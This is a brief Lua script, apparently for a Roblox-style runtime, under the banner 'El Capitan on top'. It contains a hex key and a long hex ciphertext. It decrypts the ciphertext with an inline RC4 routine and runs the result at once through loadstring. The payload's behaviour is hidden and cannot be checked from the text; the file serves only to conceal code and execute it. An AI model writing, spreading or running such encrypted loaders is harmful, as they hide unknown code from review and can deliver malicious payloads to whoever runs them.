--[[ ⚓ El Capitan on top ]]
local k="34876aee874ec4c61a030e9a84f2f491157fce102639af7641195723c4198a8d"
local d="200c26a013a7fdb369da48bfd059391c62ad2d149b68aa0451b704c28bbda3aea1e4c43e3e2959a73f798bc8d72320863a852bca6b00a3214e4875a3d203267590e51a5c8f2bbc661da98e26a47a08914eeec8ef3ea6344383d9834cdeda019502e8f978cffd3a0a048c5131d56f6b55a529f92120de8e5044d6f0e2723bb5cf93464cbf6305f78a7465f85f2b270255d20371e2ecee0644312fa2b58d65d83c2bea8ec2989991de4b4f4189cb66d6303130e9dc25561bfcff3b1e56b4b1f30d689b78deb8606c97d1b1fa2eaa80c3f09bd92898a369dbc7a0a936af96cc1dd5b60dad1778c1d34808e270b5e86b0abf0b7fd1ac72fb11849cb2b7e2c8d0fa01d2ba2ce88d84792ef7ff6beff78e3a5b40709dd0bc07502201b6fa62daf126a2e663eae2b535e576cac79b3a891e89773094cdf7cd74"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
